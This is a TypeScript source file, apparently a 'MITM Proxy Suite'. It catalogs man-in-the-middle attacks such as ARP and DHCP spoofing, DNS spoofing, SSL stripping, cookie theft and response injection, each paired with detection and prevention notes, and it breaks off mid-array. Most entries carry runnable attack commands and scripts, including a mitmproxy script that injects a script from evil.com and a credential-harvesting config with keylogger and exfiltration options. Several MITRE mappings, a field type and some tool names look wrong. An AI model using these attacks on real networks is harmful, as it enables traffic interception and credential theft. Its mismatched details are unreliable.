/**
 * SECURITI MITM Proxy Suite v2.0
 * Port: 3126
 * Purpose: Comprehensive Man-in-the-Middle Attack Simulation & Defense Tool
 * 
 * Features:
 * - ARP/DHCP Spoofing Simulation
 * - DNS Spoofing/Proxying
 * - SSL Stripping & TLS Interception
 * - Session Hijacking/Cookie Theft
 * - Protocol-Specific Attacks (HTTP, FTP, IMAP, SMB, etc.)
 * - Credential Harvesting
 * - Detection & Prevention Configuration
 * - Tools Integration (Bettercap, mitmproxy, Wireshark, Snort/Suricata)
 */

const PORT = 3126;

// ============== TYPE DEFINITIONS ==============

interface MITMAttack {
  id: string;
  name: string;
  category: string;
  subcategory: string;
  difficulty: 'easy' | 'medium' | 'hard' | 'expert';
  impact: 'informational' | 'low' | 'medium' | 'high' | 'critical';
  detectability: 'easy' | 'medium' | 'hard';
  description: string;
  prerequisites: string[];
  attackFlow: string[];
  codeExample: string;
  detectionMethods: string[];
  prevention: string[];
  toolsUsed: string[];
  mitreMapping?: string;
}

interface ProtocolAttack {
  id: string;
  name: string;
  protocol: string;
  port: number;
  description: string;
  attackTypes: string[];
  captureMethod: string;
  extractionRegex: string;
  mitigation: string[];
}

interface CredentialHarvestConfig {
  type: string;
  targetUrl: string;
  cloneOptions: {
    cloneCss: boolean;
    cloneJs: boolean;
    injectKeylogger: boolean;
    capture2FA: boolean;
  };
  exfiltrationEndpoint: string;
  stealthOptions: {
    minimizePage: boolean;
    obfuscateCode: boolean;
    delaySubmission: boolean;
  };
}

interface DetectionRule {
  id: string;
  name: string;
  category: string;
  severity: 'info' | 'low' | 'medium' | 'high' | 'critical';
  description: string;
  pattern: string;
  action: 'alert' | 'block' | 'log' | 'quarantine';
  enabled: boolean;
}

interface ToolCommand {
  tool: string;
  command: string;
  description: string;
  category: string;
}

// ============== MITM ATTACK DATABASE ==============

const mitmAttacks: MITMAttack[] = [
  // ===== ARP SPOOFING ATTACKS =====
  {
    id: 'arp-cache-poisoning',
    name: 'ARP Cache Poisoning',
    category: 'layer2',
    subcategory: 'arp-spoof',
    difficulty: 'easy',
    impact: 'high',
    detectability: 'medium',
    description: 'Poison ARP cache to intercept traffic between two hosts by sending forged ARP replies',
    prerequisites: ['Access to local network', 'Same subnet as targets', 'IP forwarding enabled'],
    attackFlow: [
      'Identify target IPs (victim and gateway)',
      'Enable IP forwarding on attacker machine',
      'Send spoofed ARP replies to victim (gateway MAC = attacker MAC)',
      'Send spoofed ARP replies to gateway (victim MAC = attacker MAC)',
      'Intercept bidirectional traffic',
      'Forward/modify packets as needed'
    ],
    codeExample: `# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# ARP spoofing with arpspoof
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1
arpspoof -i eth0 -t 192.168.1.1 192.168.1.100

# Bettercap alternative
bettercap -T 192.168.1.100 --arp-poison on/forward`,
    detectionMethods: [
      'ARP table monitoring for duplicate MAC entries',
      'Static ARP entries verification',
      'Dynamic ARP Inspection (DAI) logs',
      'Network anomaly detection systems'
    ],
    prevention: [
      'Enable Dynamic ARP Inspection (DAI) on switches',
      'Configure static ARP entries for critical hosts',
      'Implement port security with MAC limiting',
      'Use 802.1X authentication'
    ],
    toolsUsed: ['arpspoof', 'bettercap', 'Cain & Abel', 'Ettercap', 'scapy'],
    mitreMapping: 'T1597.002'
  },
  {
    id: 'arp-flooding',
    name: 'ARP Flooding / CAM Table Overflow',
    category: 'layer2',
    subcategory: 'arp-spoof',
    difficulty: 'easy',
    impact: 'medium',
    detectability: 'easy',
    description: 'Flood switch MAC address table to cause fail-open hub mode, allowing traffic sniffing',
    prerequisites: ['Physical access or compromised host on network'],
    attackFlow: [
      'Generate thousands of random MAC addresses',
      'Send ARP packets with random source MACs',
      'Fill switch CAM table to capacity',
      'Switch enters fail-open hub mode',
      'All broadcast traffic visible on all ports'
    ],
    codeExample: `# Using macof (part of dsniff suite)
macof -i eth0 -s victim-ip

# Bettercap ARP flood
bettercap --spoofer arp flood -T TARGET_IP

# Scapy implementation
from scapy.all import *
sendp(Ether(src=RandMAC(), dst="ff:ff:ff:ff:ff:ff")/ARP(psrc=RandIP()), loop=1, inter=0)`,
    detectionMethods: [
      'MAC address count monitoring per port',
      'Unusual broadcast/multicast traffic patterns',
      'Switch port utilization spikes',
      'MAC flapping alerts'
    ],
    prevention: [
      'Port security with MAC limiting (port-security maximum)',
      'DHCP snooping to validate MAC sources',
      'Enable Dynamic ARP inspection',
      'Configure storm control'
    ],
    toolsUsed: ['macof', 'bettercap', 'Yersinia', 'scapy'],
    mitreMapping: 'T1597.002'
  },
  {
    id: 'gratuitous-arp',
    name: 'Gratuitous ARP Spoofing',
    category: 'layer2',
    subcategory: 'arp-spoof',
    difficulty: 'easy',
    impact: 'high',
    detectability: 'medium',
    description: 'Send unsolicited ARP replies to update victim cache without request',
    prerequisites: ['Local network access', 'Knowledge of target IP/MAC'],
    attackFlow: [
      'Identify target IP to impersonate',
      'Craft gratuitous ARP packet',
      'Broadcast unsolicited ARP reply',
      'Victim updates ARP cache automatically',
      'Traffic redirected to attacker'
    ],
    codeExample: `# Send gratuitous ARP using arping
arping -U -I eth0 -s 192.168.1.1 00:11:22:33:44:55

# Scapy gratuitous ARP
send(Ether(src="attacker_mac", dst="ff:ff:ff:ff:ff:ff")/
     ARP(op=2, psrc="gateway_ip", hwsrc="attacker_mac"))`,
    detectionMethods: [
      'Monitor for unsolicited ARP responses',
      'Compare ARP responses against known-good table',
      'Alert on MAC address changes for gateways'
    ],
    prevention: [
      'DAI with DHCP snooping binding table',
      'Static ARP for infrastructure devices',
      'ARP monitoring tools (Arpwatch)'
    ],
    toolsUsed: ['arping', 'scapy', 'ettercap'],
    mitreMapping: 'T1597.002'
  },

  // ===== DHCP SPOOFING ATTACKS =====
  {
    id: 'dhcp-rogue-server',
    name: 'Rogue DHCP Server',
    category: 'layer2',
    subcategory: 'dhcp-spoof',
    difficulty: 'medium',
    impact: 'critical',
    detectability: 'medium',
    description: 'Deploy malicious DHCP server to control client network configuration',
    prerequisites: ['Network access', 'DHCP server software', 'Faster response than legitimate server'],
    attackFlow: [
      'Set up rogue DHCP server on network',
      'Configure malicious options (DNS gateway, WPAD)',
      'Respond faster than legitimate DHCP server',
      'Clients receive malicious configuration',
      'Redirect DNS queries or set evil proxy'
    ],
    codeExample: `# Using dnsmasq as rogue DHCP
dnsmasq -C dhcp.conf
# dhcp.conf:
# interface=eth0
# dhcp-range=192.168.1.50,192.168.1.150,12h
# dhcp-option=3,192.168.1.100  # Malicious gateway
# dhcp-option=6,192.168.1.100  # Malicious DNS
# dhcp-option=252,"http://evil.com/proxy.pac"  # WPAD

# Yersinia DHCP attack
yersinia -D -I eth0`,
    detectionMethods: [
      'DHCP snooping with trusted port configuration',
      'Multiple DHCP server detection alerts',
      'DHCP offer analysis for unauthorized servers'
    ],
    prevention: [
      'Enable DHCP snooping on all access switches',
      'Configure trusted ports (uplinks only)',
      'Deploy DHCP server inventory and monitoring',
      'Use 802.1X with dynamic VLAN assignment'
    ],
    toolsUsed: ['dnsmasq', 'isc-dhcp-server', 'Yersinia', 'responder'],
    mitreMapping: 'T1557.005'
  },
  {
    id: 'dhcp-starvation',
    name: 'DHCP Starvation Attack',
    category: 'layer2',
    subcategory: 'dhcp-spoof',
    difficulty: 'medium',
    impact: 'high',
    detectability: 'easy',
    description: 'Exhaust DHCP address pool to cause DoS or enable rogue DHCP',
    prerequisites: ['Network access', 'DHCP client simulation capability'],
    attackFlow: [
      'Generate random MAC addresses',
      'Send DHCP DISCOVER with each fake MAC',
      'Receive and accept DHCP OFFERs',
      'Exhaust entire address pool',
      'New clients cannot obtain IP or use rogue server'
    ],
    codeExample: `# Using dhcpcstarve (Yersinia)
yersinia -F -I eth0 -M 00:11:22:33:44:55

# Scapy DHCP starvation
from scapy.all import *
for i in range(255):
    mac = RandMAC()
    pkt = Ether(src=mac)/IP(src="0.0.0.0",dst="255.255.255.255")/\
           UDP(sport=68,dport=67)/BOOTP(chaddr=mac)/DHCP(options=[("message-type","discover"),"end"])
    sendp(pkt)`,
    detectionMethods: [
      'DHCP request rate monitoring',
      'Unusual MAC churn on ports',
      'Address pool exhaustion alerts'
    ],
    prevention: [
      'Port security with MAC limiting',
      'DHCP snooping with rate limiting',
      'DHCP reservation for known clients',
      'Monitor DHCP lease utilization'
    ],
    toolsUsed: ['Yersinia', 'scapy', 'Gobbler'],
    mitreMapping: 'T1499'
  },
  {
    id: 'dhcp-option-injection',
    name: 'DHCP Option Injection (WPAD/PAC)',
    category: 'layer2',
    subcategory: 'dhcp-spoof',
    difficulty: 'medium',
    impact: 'high',
    detectability: 'hard',
    description: 'Inject malicious proxy auto-config via DHCP option 252',
    prerequisites: ['Rogue DHCP or DHCP interception capability'],
    attackFlow: [
      'Position as MITM or deploy rogue DHCP',
      'Include option 252 (WPAD URL) in offers',
      'Point PAC file to attacker-controlled host',
      'Clients configure browser proxy via PAC',
      'All HTTP(S) traffic routes through attacker'
    ],
    codeExample: `# Rogue DHCP with WPAD injection
dhcp-option=252,"http://10.0.0.1/proxy.pac"
# PAC file content:
# function FindProxyForURL(url, host) {
#   return "PROXY 10.0.0.1:8080";
# }

# Responder WPAD mode
Responder -I eth0 -wP`,
    detectionMethods: [
      'WPAD/PAC file integrity monitoring',
      'DHCP option 252 presence detection',
      'Proxy configuration anomaly detection'
    ],
    prevention: [
      'Disable WPAD/DHCP auto-proxy in group policy',
      'Block outbound port 252 if not needed',
      'Use explicit proxy configuration',
      'Monitor for new proxy configurations'
    ],
    toolsUsed: ['Responder', 'dnsmasq', 'mitmproxy'],
    mitreMapping: 'T1557.005'
  },

  // ===== DNS SPOOFING ATTACKS =====
  {
    id: 'dns-spoofing-local',
    name: 'Local DNS Spoofing',
    category: 'dns',
    subcategory: 'dns-spoof',
    difficulty: 'easy',
    impact: 'critical',
    detectability: 'hard',
    description: 'Return malicious IP addresses for DNS queries in MITM position',
    prerequisites: ['MITM position (ARP/DHCP)', 'DNS query visibility'],
    attackFlow: [
      'Achieve MITM position via ARP/DHCP spoofing',
      'Intercept DNS queries (port 53)',
      'Match queries against spoof list',
      'Return attacker-controlled IP address',
      'Victim connects to malicious server'
    ],
    codeExample: `# Using dnsspoof (dsniff suite)
dnsspoof -i eth0 -f targets.txt
# targets.txt format:
# *.google.com
# *.bank.com
# login.microsoftonline.com

# Bettercap DNS spoofing
bettercap --dns.spoof.domains=*.com --dns.spoof.all=true --dns.spoof.address=192.168.1.100`,
    detectionMethods: [
      'DNSSEC validation (detects tampered responses)',
      'DNS logging and query/response comparison',
      'Certificate pinning (catches HTTPS mismatches)',
      'Certificate Transparency logs'
    ],
    prevention: [
      'Deploy DNSSEC for all zones',
      'Enforce DNS over HTTPS (DoH) or TLS (DoT)',
      'Implement certificate pinning in applications',
      'Monitor CT logs for unauthorized certificates'
    ],
    toolsUsed: ['dnsspoof', 'Ettercap', 'bettercap', 'mitmproxy'],
    mitreMapping: 'T1595.001'
  },
  {
    id: 'dns-cache-poisoning',
    name: 'DNS Cache Poisoning (Kaminsky-style)',
    category: 'dns',
    subcategory: 'dns-spoof',
    difficulty: 'hard',
    impact: 'critical',
    detectability: 'hard',
    description: 'Poison recursive resolver cache with forged responses',
    prerequisites: ['Ability to send queries to target resolver', 'Transaction ID prediction'],
    attackFlow: [
      'Identify target recursive resolver',
      'Send many queries for non-existent names',
      'Forge responses with guessed transaction IDs',
      'Include authoritative NS record pointing to attacker',
      'Resolver caches poisoned entry',
      'All subsequent queries return malicious IP'
    ],
    codeExample: `# Conceptual Kaminsky attack
# Requires precise timing and ID guessing
# Tools: Metasploit module auxiliary/spoof/dns/poison

# Modern variant considerations:
# - Random source port (0x20-bit encoding helps)
# - Case-sensitive domain matching defense
# - DNS cookies protection`,
    detectionMethods: [
      'DNS query logging with response validation',
      'Unusual external NS record appearances',
      'Cache content monitoring'
    ],
    prevention: [
      'Source port randomization',
      '0x20-bit case encoding (case randomization)',
      'DNS cookies (EDNS COOKIES)',
      'Keep TTL low for sensitive records'
    ],
    toolsUsed: ['Metasploit', 'custom scripts', 'dnsperf'],
    mitreMapping: 'T1595.001'
  },
  {
    id: 'dns-takeover',
    name: 'DNS Takeover / Subdomain Hijacking',
    category: 'dns',
    subcategory: 'dns-spoof',
    difficulty: 'medium',
    impact: 'high',
    detectability: 'medium',
    description: 'Take over dangling DNS records pointing to decommissioned services',
    prerequisites: ['Discovery of dangling CNAME/A records', 'Control of takeover candidate'],
    attackFlow: [
      'Enumerate organization DNS records',
      'Identify CNAMEs pointing to cloud services',
      'Check if referenced resources exist',
      'Claim abandoned resource (S3 bucket, Heroku, etc.)',
      'Host malicious content at taken-over endpoint'
    ],
    codeExample: `# Automated DNS takeover discovery
# Tools: can-i-take-over, tko-subs, dnsrecon

# Manual check process:
# 1. dig CNAME target.example.com
# 2. Check if target exists
# 3. If 404/S3 bucket missing -> vulnerable!
# 4. Create resource with same name
# 5. Host phishing page or collect data`,
    detectionMethods: [
      'DNS record change monitoring',
      'Cloud asset inventory tracking',
      'CNAME chain validation'
    ],
    prevention: [
      'Regular DNS record audits',
      'Cloud asset lifecycle management',
      'Automated dangling record detection',
      'Remove unused DNS records promptly'
    ],
    toolsUsed: ['can-i-take-over', 'tko-subs', 'dnsrecon', 'subjack'],
    mitreMapping: 'T1584.002'
  },

  // ===== SSL/TLS ATTACKS =====
  {
    id: 'ssl-stripping',
    name: 'SSL Stripping (Downgrade Attack)',
    category: 'ssl',
    subcategory: 'ssl-strip',
    difficulty: 'easy',
    impact: 'critical',
    detectability: 'medium',
    description: 'Downgrade HTTPS connections to HTTP to capture credentials in cleartext',
    prerequisites: ['MITM position', 'SSLstrip or similar tool'],
    attackFlow: [
      'Achieve MITM position (ARP/DHCP)',
      'Launch SSLstrip to intercept HTTPS links',
      'Convert all https:// links to http://',
      'Establish HTTP connection to server',
      'Serve content to victim over HTTP',
      'Capture credentials submitted in cleartext'
    ],
    codeExample: `# Classic SSLstrip
sslstrip -l 8080 -w captured.log

# iptables redirect to SSLstrip
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 8080

# SSLstrip+ (evades HSTS partially)
sslstrip++ -l 8080 -w log.txt`,
    detectionMethods: [
      'HSTS header enforcement',
      'Browser HTTPS-only mode warnings',
      'Mixed content warnings in browser',
      'Certificate error indicators'
    ],
    prevention: [
      'Deploy HSTS with max-age >= 31536000',
      'Submit domains to HSTS preload list',
      'Use HTTPS-only redirects on server',
      'Implement HSTS preloading in browsers'
    ],
    toolsUsed: ['sslstrip', 'sslstrip+', 'bettercap', 'mitmproxy'],
    mitreMapping: 'T1557.002'
  },
  {
    id: 'ssl-interception',
    name: 'SSL/TLS Interception (MITM Certificate)',
    category: 'ssl',
    subcategory: 'tls-intercept',
    difficulty: 'medium',
    impact: 'critical',
    detectability: 'medium',
    description: 'Generate forged certificates to intercept encrypted traffic',
    prerequisites: ['CA certificate installed on victim', 'MITM position'],
    attackFlow: [
      'Generate or obtain CA certificate',
      'Install CA cert on victim device (social engineering, malware)',
      'Position as MITM on network',
      'Intercept TLS handshake',
      'Present forged certificate signed by rogue CA',
      'Decrypt, inspect, re-encrypt traffic'
    ],
    codeExample: `# mitmproxy with custom CA
mitmproxy --mode transparent --showhost -w capture.pcap

# Generate CA and install
mitmproxy --set confdir=~/.mitmproxy
# Export cert: ~/./mitmproxy/mitmproxy-ca-cert.pem

# Transparent proxy setup
iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-port 8080`,
    detectionMethods: [
      'Certificate pinning (HPKP/public key)',
      'CT log monitoring for unexpected certs',
      'Certificate chain validation',
      'Unknown CA warnings in browsers'
    ],
    prevention: [
      'Implement certificate pinning in mobile apps',
      'Monitor Certificate Transparency logs',
      'Use HPKP headers (deprecated but still useful)',
      'Deploy enterprise cert management'
    ],
    toolsUsed: ['mitmproxy', 'Charles Proxy', 'Burp Suite', 'Fiddler'],
    mitreMapping: 'T1557.002'
  },
  {
    id: 'certificate-pinning-bypass',
    name: 'Certificate Pinning Bypass',
    category: 'ssl',
    subcategory: 'tls-intercept',
    difficulty: 'hard',
    impact: 'critical',
    detectability: 'hard',
    description: 'Bypass application-level certificate pinning to enable MITM',
    prerequisites: ['Rooted/jailbroken device', 'Ability to modify app binary'],
    attackFlow: [
      'Identify target app uses cert pinning',
      'Root/jailbreak target device',
      'Patch app binary (Frida/Xposed/module)',
      'Disable or bypass pinning validation',
      'Install attacker CA certificate',
      'Perform standard TLS interception'
    ],
    codeExample: `# Frida script to bypass SSL pinning
Java.perform(function() {
  var CertificatePinManager = Java.use('...');
  CertificatePinManager.checkServerTrusted.implementation = function() {
    console.log('[+] Bypassed certificate pinning!');
    return;
  };
});

# Objection automatic bypass
 objection -g com.target.app explore
 objection -g com.target.app android sslpinning disable`,
    detectionMethods: [
      'Integrity checks on app binary',
      'Root/jailbreak detection',
      'Runtime attestation',
      'Frida/server detection'
    ],
    prevention: [
      'Multi-layer pinning (backup pins)',
      'Root/jailbreak detection with anti-tamper',
      'Code obfuscation and integrity checks',
      'Runtime environment verification'
    ],
    toolsUsed: ['Frida', 'Objection', 'Xposed', 'Magisk modules'],
    mitreMapping: 'T1557.002'
  },
  {
    id: 'crime-breach',
    name: 'CRIME/BREACH Compression Side-Channel',
    category: 'ssl',
    subcategory: 'side-channel',
    difficulty: 'hard',
    impact: 'high',
    detectability: 'hard',
    description: 'Extract secrets from compressed encrypted traffic via size analysis',
    prerequisites: ['MITM position', 'TLS compression enabled (CRIME) or HTTP compression (BREACH)'],
    attackFlow: [
      'Position as MITM between victim and server',
      'Observe encrypted traffic sizes',
      'Inject known content near secret (e.g., CSRF token)',
      'Measure compression ratio changes',
      'Determine secret byte-by-byte based on size differences',
      'Reconstruct full secret value'
    ],
    codeExample: `# BREACH attack proof of concept
# Requires: HTTP compression + reflected input + secret in response

# Tool: breachattacktool
python breach.py --url "https://target/search?q={payload}" \\
  --token-pattern "csrf_token=value" \\
  --alphabet "abcdefghijklmnopqrstuvwxyz0123456789"

# CRIME (TLS compression - mostly patched)
# Same concept but with TLS-level compression`,
    detectionMethods: [
      'Compression ratio analysis',
      'Request pattern frequency detection',
      'Statistical analysis of response sizes',
      'Timing correlation attacks'
    ],
    prevention: [
      'Disable TLS compression (modern servers do this)',
      'Randomize secrets per request (CSRF tokens)',
      'Add random padding to responses',
      'Use length-hiding techniques'
    ],
    toolsUsed: ['breachattacktool', 'CRIME PoC', 'custom scripts'],
    mitreMapping: 'T1557.006'
  },

  // ===== SESSION HIJACKING ATTACKS =====
  {
    id: 'session-cookie-theft',
    name: 'Session Cookie Theft (Sidejacking)',
    category: 'session',
    subcategory: 'hijack',
    difficulty: 'medium',
    impact: 'critical',
    detectability: 'medium',
    description: 'Steal session cookies to impersonate authenticated users',
    prerequisites: ['Network access (WiFi/sniffing)', 'Unencrypted session transport'],
    attackFlow: [
      'Position to capture network traffic',
      'Filter for HTTP cookie headers',
      'Extract session identifier cookies',
      'Inject stolen cookie into attacker browser',
      'Access authenticated session as victim'
    ],
    codeExample: `# Capture cookies with tcpdump
tcpdump -i eth0 -A'src host victim_ip and dst port 80' | grep -i "cookie\\|session"

# Firesheep-style automation
# Use Ferret/Hamster for sidejacking
ferret -i eth0

# Extract from PCAP
tshark -r capture.pcap -Y "http.cookie" -T fields -e http.cookie`,
    detectionMethods: [
      'Secure flag enforcement (cookies only sent over TLS)',
      'HttpOnly flag (prevents JS access)',
      'SameSite attribute (prevents cross-site)',
      'Session binding to IP/User-Agent'
    ],
    prevention: [
      'Set Secure flag on all session cookies',
      'Set HttpOnly to prevent JavaScript access',
      'Set SameSite=Strict or Lax',
      'Implement short session timeouts',
      'Bind sessions to client fingerprint'
    ],
    toolsUsed: ['Wireshark', 'tcpdump', 'Firesheep', 'Ferret', 'Hamster', 'Cookie Cadger'],
    mitreMapping: 'T1563.002'
  },
  {
    id: 'session-fixation',
    name: 'Session Fixation',
    category: 'session',
    subcategory: 'hijack',
    difficulty: 'medium',
    impact: 'high',
    detectability: 'hard',
    description: 'Fix victim session ID before login, then use it after authentication',
    prerequisites: ['Application vulnerable to fixation', 'Ability to set session cookie'],
    attackFlow: [
      'Connect to target application',
      'Receive initial session ID',
      'Craft link with fixed session ID',
      'Trick victim into clicking link (phishing)',
      'Victim authenticates with fixed session',
      'Attacker uses same session ID post-authentication'
    ],
    codeExample: `# Session fixation attack flow
# 1. Attacker gets session: PHPSESSID=fixed123
# 2. Craft URL: https://target.com/login?PHPSESSID=fixed123
# 3. Victim clicks and authenticates
# 4. Attacker uses: Cookie: PHPSESSID=fixed123

# Test with manual cookie setting
curl -v --cookie "JSESSIONID=ATTACKER_SESSION" https://target.com/login`,
    detectionMethods: [
      'Session regeneration on authentication',
      'Session creation timestamp monitoring',
      'Concurrent session detection'
    ],
    prevention: [
      'Regenerate session ID on authentication',
      'Reject pre-existing session IDs at login',
      'Bind session to IP address changes',
      'Implement session expiration policies'
    ],
    toolsUsed: ['curl', 'Burp Suite', 'manual testing'],
    mitreMapping: 'T1563.002'
  },
  {
    id: 'token-interception',
    name: 'OAuth/JWT Token Interception',
    category: 'session',
    subcategory: 'hijack',
    difficulty: 'hard',
    impact: 'critical',
    detectability: 'hard',
    description: 'Intercept OAuth tokens or JWT during authentication flow',
    prerequisites: ['MITM position', 'Understanding of OAuth/OpenID Connect flows'],
    attackFlow: [
      'Position as MITM during OAuth flow',
      'Intercept authorization code or token',
      'Exchange code for token (if code intercepted)',
      'Use stolen token to access API/resources',
      'Maintain access until token expires'
    ],
    codeExample: `# Intercept OAuth authorization code
# Monitor redirect_uri during OAuth flow
# Capture code parameter exchange

# JWT token abuse
# Decode and analyze JWT
echo "eyJhbGci..." | base64 -d
# Modify claims if no signature validation
# Forge new token if weak secret`,
    detectionMethods: [
      'PKCE (Proof Key for Code Exchange) usage',
      'Token binding to client certificate',
      'Redirect URI whitelist strictness',
      'Token introspection monitoring'
    ],
    prevention: [
      'Always use PKCE for public clients',
      'Validate redirect URIs strictly',
      'Use short-lived tokens with refresh rotation',
      'Implement token revocation capabilities'
    ],
    toolsUsed: ['mitmproxy', 'Burp Suite', 'jwt.io', 'oauth playgrounds'],
    mitreMapping: 'T1563.002'
  },

  // ===== HTTP MANIPULATION ATTACKS =====
  {
    id: 'header-injection',
    name: 'HTTP Header Injection (CRLF/HRS)',
    category: 'http',
    subcategory: 'injection',
    difficulty: 'medium',
    impact: 'high',
    detectability: 'medium',
    description: 'Inject arbitrary HTTP headers via CRLF characters',
    prerequisites: ['User-controllable header values', 'Insufficient input validation'],
    attackFlow: [
      'Find injection point (header value user controls)',
      'Inject CRLF (\\r\\n) followed by malicious header',
      'Possible attacks: XSS, response splitting, cache poisoning',
      'Header injection leads to secondary exploitation'
    ],
    codeExample: `# CRLF injection in header
# Normal: User-Agent: Mozilla/5.0
# Injected: User-Agent: Mozilla/5.0\\r\\nX-Forwarded-For: 127.0.0.1

# HTTP Response Splitting
# Location: /home\\r\\n\\r\\n<html>evil</html>

# Cache poisoning via header injection
# X-Forwarded-Host: evil.com (affects absolute URLs)`,
    detectionMethods: [
      'Input validation for CRLF characters',
      'Response header anomaly detection',
      'Security scanner testing'
    ],
    prevention: [
      'Encode/sanitize CRLF in user inputs',
      'Use framework-provided header functions',
      'Implement strict input validation',
      'HTTP-only cookie flags'
    ],
    toolsUsed: ['Burp Scanner', 'manual testing', 'security scanners'],
    mitreMapping: 'T1563.001'
  },
  {
    id: 'response-injection',
    name: 'HTTP Response Injection',
    category: 'http',
    subcategory: 'injection',
    difficulty: 'medium',
    impact: 'high',
    detectability: 'medium',
    description: 'Inject malicious content into HTTP responses via MITM',
    prerequisites: ['MITM position', 'Ability to modify responses'],
    attackFlow: [
      'Achieve MITM position',
      'Intercept HTTP response from server',
      'Parse HTML/JS/CSS content',
      'Inject malicious payload (keylogger, beacon, crypto miner)',
      'Forward modified response to victim',
      'Payload executes in victim browser context'
    ],
    codeExample: `# mitmproxy injection script
from mitmproxy import http

class Injector:
    def response(self, flow: http.HTTPFlow):
        if b"</body>" in flow.response.content:
            payload = b'<script src="https://evil.com/beacon.js"></script></body>'
            flow.response.content = flow.response.content.replace(b"</body>", payload)

# Run: mitmproxy -s injector.py`,
    detectionMethods: [
      'Content Integrity verification (SRI)',
      'CSP violation detection and reporting',
      'Subresource Integrity hash checking',
      'Content-Length mismatch detection'
    ],
    prevention: [
      'Enforce HTTPS everywhere (HSTS)',
      'Implement Content Security Policy (CSP)',
      'Use Subresource Integrity (SRI) hashes',
      'Deploy certificate transparency monitoring'
    ],
    toolsUsed: ['mitmproxy', 'Burp Suite', 'Charles Proxy'],
    mitreMapping: 'T1557.002'
  },
  {
    id: 'cookie-injection',
    name: 'Cookie Injection/Theft',
    category: 'http',
    subcategory: 'injection',
    difficulty: 'medium',
    impact: 'high',
    detectability: 'medium',
    description: 'Inject malicious cookies or steal existing ones via MITM',
    prerequisites: ['MITM position', 'Cookie visibility/modification ability'],
    attackFlow: [
      'Position as MITM',
      'Intercept Set-Cookie headers in responses',
      'Modify cookie attributes (remove Secure, HttpOnly)',
      'Inject additional tracking cookies',
      'Steal session cookies for later use'
    ],
    codeExample: `# Remove security flags from cookies
from mitmproxy import http

def response(flow):
    hdr = flow.response.headers
    if 'set-cookie' in hdr:
        cookie = hdr['set-cookie']
        # Remove secure flag
        cookie = cookie.replace('; Secure', '')
        # Remove httpOnly
        cookie = cookie.replace('; HttpOnly', '')
        hdr['set-cookie'] = cookie`,
    detectionMethods: [
      'Cookie attribute auditing',
      'Unexpected cookie appearance',
      'Cookie consent monitoring'
    ],
    prevention: [
      'Always set Secure and HttpOnly flags',
      'Use SameSite attribute appropriately',
      'Implement cookie integrity checks',
      'Audit third-party cookie usage'
    ],
    toolsUsed: ['mitmproxy', 'Burp Suite', 'EditThisCookie extension'],
    mitreMapping: 'T1557.002'
  },

  // ===== WEBSOCKET INTERCEPTION =====
  {
    id: 'websocket-intercept',
    name: 'WebSocket Interception',
    category: 'protocol',
    subcategory: 'websocket',
    difficulty: 'hard',
    impact: 'medium',
    detectability: 'hard',
    description: 'Intercept and modify WebSocket communications in real-time',
    prerequisites: ['MITM proxy supporting WebSockets', 'WS/WSS traffic visibility'],
    attackFlow: [
      'Set up MITM proxy with WS support',
      'Handle WebSocket upgrade handshake',
      'Intercept individual frames',
      'Modify frame content (inject, delete, alter)',
      'Forward modified frames to destination',
      'Real-time message manipulation'
    ],
    codeExample: `# mitmproxy WebSocket interception
from mitmproxy import http

def websocket_message(flow):
    if flow.websocket.message_text:
        msg = flow.websocket.message_text
        # Log all messages
        print(f"[WS] {msg}")
        # Optionally modify
        if "password" in msg.lower():
            flow.websocket.message_text = "***REDACTED***"`,
    detectionMethods: [
      'WSS (WebSocket Secure) enforcement',
      'Message origin validation',
      'Frame integrity checks',
      'Rate limiting per connection'
    ],
    prevention: [
      'Always use WSS (wss://) instead of ws://',
      'Validate Origin header strictly',
      'Implement server-side message validation',
      'Use authentication tokens in handshake'
    ],
    toolsUsed: ['mitmproxy', 'Burp Suite Professional', 'Wireshark'],
    mitreMapping: 'T1557.002'
  },

  // ===== BGP HIJACKING CONCEPTS =====
  {
    id: 'bgp-hijacking',
    name: 'BGP Hijacking Concepts',
    category: 'network',
    subcategory: 'bgp',
    difficulty: 'expert',
    impact: 'critical',
    detectability: 'medium',
    description: 'Announce fraudulent BGP routes to divert traffic through attacker network',
    prerequisites: ['AS number', 'BGP peer relationship', 'Misconfigured/compromised router'],
    attackFlow: [
      'Establish BGP peer with victim ISP (or compromise router)',
      'Announce more specific prefix for target network',
      'Other ISPs prefer more specific route',
      'Traffic destined for victim flows through attacker',
      'Perform MITM or drop traffic (blackholing)',
      'May affect large portions of internet'
    ],
    codeExample: `# BGP hijack announcement example
! On Cisco router
router bgp ATTACKER_AS
  network 203.0.113.0/24
  neighbor PEER_IP route-map HIJACK out
  
route-map HIJACK permit 10
  match ip address prefix-list VICTIM_PREFIX
  set as-path prepend
  
# Detection: Looking Glass, BGPStream, CIDR Report`,
    detectionMethods: [
      'RPKI (Resource Public Key Infrastructure) validation',
      'BGP monitoring services (BGPStream, ARTEMIS)',
      'Looking glass comparisons',
      'Unusual route announcements alerts'
    ],
    prevention: [
      'Deploy RPKI and validate ROAs',
      'Implement BGP monitoring and alerting',
      'Use prefix filtering with IRR data',
      'Implement BGPsec where available'
    ],
    toolsUsed: ['Quagga/FRR', 'BGPStream', 'ARTEMIS', 'RIPE Stat'],
    mitreMapping: 'T1585'
  }
];

// ============== PROTOCOL-SPECIFIC ATTACK DATABASE ==============

const protocolAttacks: ProtocolAttack[] = [
  {
    id: 'http-manipulation',
    name: 'HTTP/HTTPS Manipulation',
    protocol: 'HTTP/HTTPS',
    port: [80, 443, 8080, 8443],
    description: 'Full HTTP request/response manipulation including method, headers, body, status codes',
    attackTypes: ['Request modification', 'Response injection', 'Status code alteration', 'Header manipulation', 'Body replacement'],
    captureMethod: 'mitmproxy/Burp Suite transparent proxy',
    extractionRegex: '(?i)(password|token|secret|api_key|authorization)[=:]["\']?([^"\']+) ',
    mitigation: ['HSTS enforcement', 'Certificate pinning', 'CSP headers', 'SRI hashes']
  },
  {
    id: 'ftp-credential-capture',
    name: 'FTP Credential Capture',
    protocol: 'FTP',
    port: [21],
    description: 'Capture FTP authentication in cleartext (FTP sends credentials unencrypted)',
    attackTypes: ['Username/password capture', 'File transfer interception', 'Passive mode hijacking'],
    captureMethod: 'Packet sniffing on port 21',
    extractionRegex: '(USER|PASS) (.+)',
